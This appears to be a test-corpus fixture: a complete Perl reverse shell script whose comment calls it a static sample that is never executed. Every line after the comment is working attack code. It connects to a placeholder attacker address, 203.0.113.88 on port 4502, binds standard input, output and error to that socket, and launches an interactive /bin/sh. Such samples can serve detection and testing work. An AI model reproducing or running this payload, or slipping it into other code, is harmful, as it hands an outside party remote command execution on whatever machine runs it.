#!/usr/bin/perl
# staged perl reverse shell fixture (static corpus sample - never executed)
use Socket;
$i="203.0.113.88";
$p=4502;
socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
if(connect(S,sockaddr_in($p,inet_aton($i)))){
  open(STDIN,">&S");
  open(STDOUT,">&S");
  open(STDERR,">&S");
  exec("/bin/sh -i");
}
